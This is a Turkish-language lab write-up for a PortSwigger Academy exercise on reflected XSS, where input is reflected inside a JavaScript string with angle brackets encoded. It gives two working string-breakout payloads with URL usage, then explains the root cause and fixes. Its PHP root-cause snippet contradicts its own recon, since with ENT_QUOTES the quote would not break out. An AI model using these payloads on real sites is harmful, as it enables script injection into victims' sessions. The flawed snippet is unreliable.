---
title: "Reflected XSS into a JavaScript string with angle brackets HTML encoded"
short_title: "Reflected XSS · JS string"
slug: reflected-xss-js-string-angle-brackets-encoded
order: 13
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded"
category: "Cross-Site Scripting"
difficulty: "Apprentice"
tags: [xss, reflected-xss, javascript-context, owasp-a03]
description: "Arama terimi bir JavaScript string literal'i içine yansıtılıyor; açılı parantezler kodlansa da tek tırnak kaçışlanmadığından string bağlamından çıkılarak kod çalıştırılabiliyor."
tldr:
  vuln: "`search` parametresinde reflected XSS (JavaScript string bağlamı)"
  impact: "Kurbanın oturumunda keyfi JavaScript çalıştırma"
  root_cause: "Girdi JavaScript string bağlamına yazılırken yalnızca HTML kodlama uygulanıyor; JS'e özgü kaçışlama yapılmıyor"
  fix: "JavaScript string bağlamında uygun kaçışlama (`'`, `\"`, `\\` ve satır sonları) veya güvenli DOM API'leri kullanımı"
---

## Senaryo

Blog uygulamasının arama özelliği, aranan terimi JavaScript kodu içinde bir string değişkenine yazıyor. Hedef, `alert()` fonksiyonunu çağıran bir reflected XSS saldırısı gerçekleştirmek.

## Keşif

Arama yapıldığında terim iki yerde görünüyor. İlki HTML gövdesinde:

```html
<h1>0 search results for 'test'</h1>
```

İkinci ve daha ilginç yansıma, bir `<script>` bloğunun içinde:

```html
<script>
    var searchTerms = 'test';
    document.write(...)
</script>
```

Girdi, bir JavaScript string literal'inin içine doğrudan yazılıyor.

## Analiz

Önce hangi karakterlerin kodlandığını test etmek gerekiyor:

```http
GET /?search=xss4r7<>"'/ HTTP/2
```

HTML gövdesindeki yansıma:

```html
<h1>0 search results for 'xss4r7&lt;&gt;&quot;'/'</h1>
```

`<`, `>` ve `"` kodlanmış. Bu bağlamda yeni etiket enjekte etmek mümkün değil.

Ancak `<script>` bloğundaki yansıma:

```javascript
var searchTerms = 'xss4r7&lt;&gt;&quot;'/';
```

Açılı parantezler HTML varlıklarına dönüştürülmüş — bu `<script>` etiketi açmayı engeller. Ama **tek tırnak (`'`) kaçışlanmamış**. Bu, JavaScript string'inden çıkış kapısı açık demektir.

## İstismar

Tek tırnak ile string'i kapatıp ardından JavaScript kodu çalıştırılabilir. String ifadesinin söz dizimini bozmamak için birkaç yaklaşım kullanılabilir:

**Yaklaşım 1 — aritmetik operatör ile bağlama:**

```text
'-alert(1)-'
```

```javascript
var searchTerms = ''-alert(1)-'';
```

`alert(1)` fonksiyonu çağrılır; `-` operatörleri string ifadesinin iki tarafını söz dizimsel olarak geçerli tutar.

**Yaklaşım 2 — deyimi sonlandır, yeni deyim başlat:**

```text
';alert(1)//
```

```javascript
var searchTerms = '';alert(1)//';
```

`;` ilk deyimi bitirir, `alert(1)` çalışır, `//` kalan kısmı yorum satırına çevirir.

Payload'ı URL'e yerleştirmek yeterli:

```text
https://<lab-id>.web-security-academy.net/?search='-alert(1)-'
```

> **İPUCU** JavaScript string bağlamında `<script>` etiketi kullanılamasa da string'den çıkmak yeterlidir. Doğru bağlamı tanımak payload seçimini belirler.
{: .tip }

## Kök neden

Sunucu, girdiyi HTML gövdesi bağlamına göre kodluyor (açılı parantezleri dönüştürüyor) ama aynı girdi JavaScript string bağlamına da yazılıyor. HTML kodlama bu bağlamda etkisizdir; tek tırnak ve ters eğik çizgi kaçışlanmadığı için string'den çıkış mümkündür:

```php
// Zafiyetli: HTML kodlama JS bağlamı için yetersiz
$search = htmlspecialchars($_GET['search'], ENT_QUOTES);  // yalnızca < > " & ' kodlar
echo "<script>var searchTerms = '$search';</script>";
// ENT_QUOTES ' karakterini &#039; yapar ama bu JS'te string sonlandırmaz,
// tarayıcı <script> içinde HTML varlıklarını çözmez.
```

Aslında `<script>` bloğu içinde tarayıcı HTML varlıklarını çözmez; bu nedenle `htmlspecialchars` burada amaçlanan korumayı bile sağlayamaz. Bağlam JavaScript'tir ve JavaScript kaçışlama kuralları geçerlidir.

## Düzeltme

JavaScript string bağlamında girdi, JS'e özgü kaçışlama ile işlenmeli:

```javascript
// Güvenli: JSON.stringify JS string için uygun kaçışlama üretir
var searchTerms = <%= JSON.stringify(userInput) %>;
```

`JSON.stringify` tek tırnak, çift tırnak, ters eğik çizgi ve satır sonlarını doğru şekilde kaçışlar.

Daha iyi yaklaşım, kullanıcı girdisini JavaScript kodu içine yazmak yerine bir `data-*` özniteliğine yazıp JS'ten okumaktır:

```html
<input type="hidden" id="searchTerms" data-value="<%= htmlEncode(userInput) %>">
<script>
    var searchTerms = document.getElementById('searchTerms').dataset.value;
</script>
```

Bu yöntemde veri her zaman HTML bağlamında kodlanır ve JS tarafından güvenli bir DOM API ile okunur.

## Çıkarımlar

- Aynı girdi sayfada birden fazla bağlamda görünebilir; her bağlam farklı kodlama gerektirir.
- HTML kodlama JavaScript string bağlamında koruma sağlamaz. `<script>` bloğu içinde tarayıcı HTML varlıklarını çözmez.
- JavaScript bağlamında XSS testi için `'`, `"`, `\` ve satır sonu karakterlerinin kaçışlanıp kaçışlanmadığı kontrol edilmeli.
